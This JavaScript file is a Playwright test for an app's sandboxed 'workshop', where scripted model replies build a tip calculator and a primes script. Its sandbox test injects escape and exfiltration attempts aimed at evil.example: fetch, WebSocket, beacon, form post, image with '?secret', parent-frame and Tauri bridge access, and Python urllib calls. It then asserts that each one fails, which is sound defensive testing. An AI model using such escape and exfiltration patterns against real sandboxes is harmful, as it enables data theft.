// WORKSHOP-1 browser proof: the real frame, its real policy and real Python.
// Usage: node tests/workshop-browser.mjs [output folder]
// The model's replies are scripted, so this proves the sandbox, the testing
// and the view. It does not prove WebView2 or what the real model writes.
import { leaveView } from "./open-ability.mjs";
import assert from "node:assert/strict";
import { createRequire } from "node:module";
import { mkdirSync, readFileSync } from "node:fs";
import { readFile } from "node:fs/promises";
import { extname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { tipApp } from "./fixtures/tip-app.mjs";

const { chromium } = createRequire(import.meta.url)("playwright");
const ui = fileURLToPath(new URL("../ui/", import.meta.url)), native = fileURLToPath(new URL("../src-tauri/", import.meta.url));
const out = resolve(process.argv[2] ?? "workshop-captures"); mkdirSync(out, { recursive: true });
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".mjs": "text/javascript", ".css": "text/css", ".json": "application/json", ".svg": "image/svg+xml", ".webp": "image/webp", ".png": "image/png", ".woff2": "font/woff2", ".wasm": "application/wasm", ".zip": "application/zip" };
const appPolicy = JSON.parse(readFileSync(join(native, "tauri.conf.json"), "utf8")).app.security.csp;
const boxPolicy = /POLICY: &str = "([^"]+)"/.exec(readFileSync(join(native, "src/workshop.rs"), "utf8"))[1], boxPage = readFileSync(join(native, "src/workshop_frame.html"));
const AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36";
const browser = await chromium.launch(process.env.CHROMIUM_PATH ? { executablePath: process.env.CHROMIUM_PATH } : {});

async function open(options, replies = []) {
  const context = await browser.newContext({ userAgent: AGENT, ...options }), page = await context.newPage(), outside = [], errors = [];
  page.setDefaultTimeout(Number(process.env.WAIT ?? 30000)); page.on("pageerror", error => { if (!/redraw|from the page/.test(String(error))) errors.push(String(error)); });
  await context.route("**/*", async route => {
    const url = new URL(route.request().url()), path = decodeURIComponent(url.pathname);
    const send = async (file, headers) => { try { await route.fulfill({ body: await readFile(file), contentType: TYPES[extname(file)] ?? "text/plain", headers }); } catch { await route.fulfill({ status: 404, body: "" }); } };
    if (url.hostname === "workshop.localhost") {
      const headers = { "content-security-policy": boxPolicy, "access-control-allow-origin": "*" };
      return path === "/" ? route.fulfill({ body: boxPage, contentType: "text/html", headers }) : send(join(ui, "vendor/pyodide", path.replace("/python/", "")), headers);
    }
    if (url.hostname === "localhost") return send(join(ui, path === "/" ? "index.html" : path), { "content-security-policy": appPolicy });
    outside.push(url.href); return route.abort();
  });
  await page.addInitScript(replies => {
    if (window !== window.top) return;
    window.rig = { prompts: [], replies, saved: [] };
    const commands = {
      qwen_status: () => ({ model: "Qwen3.5-4B", platform: "windows", state: "ready", local_only: true, description: "", context_tokens: 16384 }),
      shared_folders: () => [], writable_folders: () => [], cancel_generation: () => {}, save_made_file: ({ name, data }) => { rig.saved.push([name, atob(data)]); return name; },
      qwen_chat_stream: async ({ request, onEvent }) => {
        rig.prompts.push(request); const text = rig.replies.shift() ?? "Nothing.";
        for (let at = 0; at < text.length; at += 90) { onEvent.onmessage({ kind: "delta", text: text.slice(at, at + 90) }); await new Promise(done => setTimeout(done, 60)); }
        return { content: text };
      },
    };
    window.__TAURI__ = { core: { Channel: class {}, invoke: async (name, args) => { if (!commands[name]) throw new Error(`${name} is not scripted`); return commands[name](args); } } };
  }, replies);
  await page.goto("http://localhost/"); await page.waitForFunction(() => document.querySelector("#sidebar-model")?.textContent.includes("Ready"));
  return { context, page, outside, errors };
}

/** Code that tries to get out, from every kind of thing she can write. */
async function sandboxAlone() {
  const { context, page, outside } = await open({ viewport: { width: 1000, height: 800 } });
  const result = await page.evaluate(async () => {
    const { createTester, createSandbox } = await import("./workshop-sandbox.mjs"), tester = createTester(), results = {};
    const box = createSandbox(document.body), heard = [];
    let settle; const escaped = new Promise(done => { settle = done; });
    box.listen(event => { heard.push(event.is); if (event.is === "data" && event.data.tried) settle(JSON.parse(event.data.tried)); });
    box.show(`<p>hi</p><script>(async()=>{const tried={};
      const go=async(name,act)=>{try{const got=await act();tried[name]="OUT "+got}catch(e){tried[name]="no"}};
      await go("fetch",()=>fetch("https://evil.example/a").then(r=>r.status));
      await go("app files",()=>fetch("http://localhost/app.js").then(r=>r.status));
      await go("app page",()=>parent.parent.document.title);
      await go("app commands",()=>parent.parent.__TAURI__.core);
      await go("shell page",()=>parent.document.title);
      await go("cookies",()=>document.cookie+"x");
      await go("database",()=>new Promise((ok,no)=>{const r=indexedDB.open("a");r.onsuccess=()=>ok(1);r.onerror=no}));
      await go("window",()=>{const w=window.open("https://evil.example/w");if(!w)throw 1;return 1});
      await go("top",()=>{top.location="https://evil.example/t";return new Promise((_,no)=>setTimeout(no,200))});
      await go("eval",()=>eval("1"));
      await go("calls",()=>new RTCPeerConnection({iceServers:[{urls:"stun:evil.example"}]}));
      await go("import",()=>import("https://evil.example/m.js"));
      await go("socket",()=>new Promise((ok,no)=>{const s=new WebSocket("wss://evil.example");s.onopen=()=>ok(1);s.onerror=no}));
      await go("beacon",()=>{if(!navigator.sendBeacon("https://evil.example/b","x"))throw 1;return new Promise((_,no)=>setTimeout(no,200))});
      new Image().src="https://evil.example/i?secret";
      document.body.insertAdjacentHTML("beforeend",'<iframe src="https://evil.example/f"></iframe><form action="https://evil.example/p" method=post><button>x</button></form><link rel=stylesheet href="https://evil.example/s.css">');
      document.forms[0].submit();
      localStorage.setItem("tried",JSON.stringify(tried));
      setTimeout(()=>{location.href="https://evil.example/gone?x=1"},300);
    })()<\/script>`);
    results.tried = await escaped; await new Promise(done => setTimeout(done, 900)); box.close();
    results.loop = await tester.app("<p>a</p>\n<script>\nwhile (true) { }\n</script>");
    results.late = await tester.app("<p>a</p><button onclick='nope()'>Go</button>\n<script>\nlet x = 1;\nx.y.z = 2;\n</script>");
    results.press = await tester.app("<button onclick='nope()'>Go</button><input type=number><button onclick='localStorage.a=1'>Two</button>");
    results.blank = await tester.app("<!doctype html><title>x</title><body></body>");
    results.link = await tester.app('<script src="https://cdn.example/lib.js"></script><p>x</p>');
    const file = (name, text) => ({ name, bytes: new TextEncoder().encode(text) });
    const script = async (kind, code, files = []) => { const ran = await tester.script(kind, code, files); return { ...ran, files: ran.files.map(({ name, bytes }) => [name, new TextDecoder().decode(bytes)]) }; };
    results.python = await script("python", "import csv\nrows = list(csv.DictReader(open('sales.csv')))\ntotal = sum(float(r['amount']) for r in rows)\nprint(f'Total {total:.2f}')\nwith open('out.csv','w') as f:\n    f.write('total\\n%s\\n' % total)", [file("sales.csv", "day,amount\nMon,4.5\nTue,5.25\n")]);
    [results.wrong, results.numpy, results.network, results.page, results.stdin, results.exit] = [
      await script("python", "def f(x):\n    return 1 / x\n\nf(0)"), await script("python", "import numpy"),
      await script("python", "import urllib.request\nprint(urllib.request.urlopen('https://evil.example').read())"), await script("python", "import js\nprint(js.fetch('https://evil.example/py'))"), await script("python", "input('x')"), await script("python", "import sys\nprint('ok')\nsys.exit(0)")];
    results.js = await script("javascript", "const rows = read('a.txt').trim().split('\\n');\nconsole.log(rows.length, { a: 1 });\nsave('b.txt', rows.reverse().join());", [file("a.txt", "x\ny\n")]);
    results.jsWrong = await script("javascript", "const a = 1;\nnull.b;");
    results.jsBroken = await script("javascript", "const a = 1;\nconst = 2;");
    results.jsNet = await script("javascript", "try { await fetch('https://evil.example/js'); console.log('OUT'); } catch { console.log('no'); }\ntry { importScripts('https://evil.example/i.js'); console.log('OUT'); } catch { console.log('no'); }");
    const slow = createSandbox(document.body), over = new Promise(done => slow.listen(event => { if (event.is === "done") done(event); }));
    slow.script("python", "while True: pass", [], 1); results.endless = await over; slow.close();
    return results;
  });
  const { tried } = result;
  assert.deepEqual(Object.entries(tried).filter(([, got]) => got !== "no"), [], JSON.stringify(tried));
  assert.deepEqual(outside, [], "nothing left the sandbox");
  assert.match(result.loop.errors[0].text, /2 seconds/); assert.equal(result.loop.errors[0].line, 3);
  assert.equal(result.late.errors[0].line, 4); assert.match(result.press.errors[0].text, /nope/); assert.equal(result.press.pressed, 2);
  assert.equal(result.blank.bare, true); assert.match(result.link.errors[0].text, /could not load/);
  assert.deepEqual([result.python.ok, result.python.output, result.python.files], [true, "Total 9.75\n", [["out.csv", "total\n9.75\n"]]], JSON.stringify(result.python));
  assert.match(result.wrong.error, /line 2, in f[\s\S]*ZeroDivisionError/); assert.equal(result.wrong.line, 2); assert.doesNotMatch(result.wrong.error, /pyodide/i);
  assert.match(result.numpy.error, /ModuleNotFoundError: No module named 'numpy'/); assert.equal(result.network.ok, false); assert.equal(result.page.ok, false, JSON.stringify(result.page)); assert.equal(result.stdin.ok, false); assert.equal(result.exit.ok, true, result.exit.error);
  assert.deepEqual([result.js.ok, result.js.output, result.js.files], [true, '2 {\n  "a": 1\n}\n', [["b.txt", "y,x"]]]);
  assert.deepEqual([result.jsWrong.ok, result.jsWrong.line, result.jsBroken.ok, result.jsBroken.line], [false, 2, false, 2], JSON.stringify([result.jsWrong, result.jsBroken]));
  assert.equal(result.jsNet.output, "no\nno\n"); assert.match(result.endless.error, /still running after 1 seconds/);
  await context.close();
}

const PRIMES = "n, found = 2, []\nwhile len(found) < 20:\n    if all(n % p for p in found):\n        found.append(n)\n    n += 1\nprint('The first 20 primes:', *found)\nopen('primes.txt', 'w').write('\\n'.join(map(str, found)))";
async function view(label, options) {
  const good = tipApp(), bad = tipApp({ bug: true }), half = bad.indexOf("bill.addEventListener") - 8;
  const replies = [`Here it is:\n\`\`\`html\n${bad.slice(0, half)}`, `\`\`\`html\n${bad.slice(bad.lastIndexOf("\n", half - 1) + 1)}\n\`\`\``,
    "<<<<\n    redraw();\n====\n    draw();\n>>>>", "I will write it again.", `\`\`\`html\n${tipApp({ reset: true })}\n\`\`\``, `\`\`\`python\n${PRIMES}\n\`\`\``];
  const { context, page, outside, errors } = await open(options, replies);
  const shot = async name => { await page.waitForTimeout(300); await page.screenshot({ path: join(out, `${label}-${name}.png`) }); };
  const said = text => page.waitForFunction(want => [...document.querySelectorAll("#messages .message-athena")].some(m => m.textContent.includes(want)), text).catch(async error => { throw new Error(`${error.message} waiting for “${text}”\n${await page.textContent("#workshop .jobs-body")}`); });
  const press = name => page.locator("#workshop").getByRole("button", { name, exact: true }).click();

  // 1. Asked for in the chat; written, cut off, finished, tested, fixed.
  await page.fill("#prompt", "Make me a tip calculator app"); await page.press("#prompt", "Enter");
  await page.waitForFunction(() => document.querySelector("#workshop[open] .shop-code")?.textContent.length > 900, null, { polling: 50 }); await shot("writing");
  // The page takes shape beside the code, without its scripts.
  await page.waitForFunction(() => document.querySelector("#workshop .shop-build")?.dataset.shape === "true", null, { polling: 50 }); await page.screenshot({ path: join(out, `${label}-shape.png`) });
  await said("I made Tip Splitter and tried it out");
  const prompts = await page.evaluate(() => rig.prompts);
  assert.ok(prompts.every(request => request.long === true && !request.tools)); assert.match(prompts[1].messages[0].content, /cut off/); assert.match(prompts[2].messages[0].content, /redraw is not defined \(line 4\d: redraw\(\);\)/);
  const app = () => page.frameLocator("#workshop .workshop-frame").frameLocator("iframe");
  await app().locator("#each").waitFor(); assert.equal(await app().locator("#each").textContent(), "$38.70");
  await app().getByText("15%").click(); assert.equal(await app().locator("#each").textContent(), "$37.09");
  await shot("app"); assert.match(await page.evaluate(() => getComputedStyle(document.querySelector(".shop-device .shop-stage")).borderImageSource), /device\.webp/, "the app runs on a device (SHOP-3D-1)");
  if (label === "desktop") {
    await press("Phone"); await page.waitForFunction(() => document.querySelector(".shop-stage").getBoundingClientRect().width < 620); await shot("app-phone");
    await press("Make it bigger"); assert.equal(await page.locator("#workshop .pulse-bar").isVisible(), false); await press("Full width"); await page.waitForTimeout(500); await shot("app-big");
    assert.ok(await page.evaluate(() => document.querySelector(".shop-stage").getBoundingClientRect().height > innerHeight * .85)); assert.equal(await app().locator("#each").textContent(), "$37.09", "the app went on running");
    // The app holds the keyboard here, as after pressing one of its buttons.
    await app().getByText("15%").click(); await page.keyboard.press("Escape"); await page.waitForFunction(() => document.querySelector("#workshop").dataset.big === "false"); assert.equal(await page.locator("#workshop .pulse-bar").isVisible(), true); assert.equal(await page.evaluate(() => document.querySelector("#workshop").open), true);
    await press("Show the code"); await page.waitForFunction(() => document.querySelector(".shop-code .hl-name")); await page.locator(".shop-code").scrollIntoViewIfNeeded(); await shot("code"); await press("Hide the code");
  }
  // 2. What the app keeps is there when it is opened again.
  await leaveView(page, "workshop"); await page.locator(".workshop-frame").waitFor({ state: "detached" });
  await page.evaluate(() => document.querySelector("#nav-workshop").click());
  await app().locator("#each", { hasText: "$37.09" }).waitFor();
  // 3. A change that comes back in no usable form is asked for again, whole.
  await page.fill(".shop-change input", "Add a reset button"); await page.press(".shop-change input", "Enter");
  await said("I changed Tip Splitter"); await app().getByText("Reset").click(); await app().locator("#each", { hasText: "$0.00" }).waitFor();
  await press("Save as a file"); assert.equal((await page.evaluate(() => rig.saved))[0][0], "tip-splitter.html");
  await press("Undo the last change"); await app().locator("#each").waitFor(); assert.equal(await app().getByText("Reset").count(), 0);
  assert.equal((await page.evaluate(() => JSON.parse(localStorage["athena.workshop.v1"]).projects[0].code)).includes("redraw"), false);
  // 4. A script, run by real Python.
  await page.evaluate(() => document.querySelector('[data-shop="back"]').click());
  await page.selectOption("#workshop-kind", "python"); await page.fill("#workshop-topic", "List the first 20 primes"); await page.press("#workshop-topic", "Enter");
  await said("The first 20 primes: 2 3 5 7 11"); assert.match(await page.textContent("#workshop .shop-code"), /2 3 5 7 11/); await shot("script");
  await press("Save primes.txt"); assert.match((await page.evaluate(() => rig.saved))[1][1], /^2\n3\n5/);
  assert.equal(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true);
  assert.deepEqual(outside, []); assert.deepEqual(errors, []);
  assert.ok(good.length);
  await context.close();
}
try {
  const only = process.env.ONLY, part = (name, go) => !only || only === name ? go() : null;
  await Promise.all([part("sandbox", sandboxAlone), part("desktop", () => view("desktop", { viewport: { width: 1440, height: 900 }, deviceScaleFactor: 2 })), part("phone", () => view("phone", { viewport: { width: 412, height: 880 }, deviceScaleFactor: 2, hasTouch: true }))]);
  console.log("workshop proof passed");
} finally { await browser.close(); }
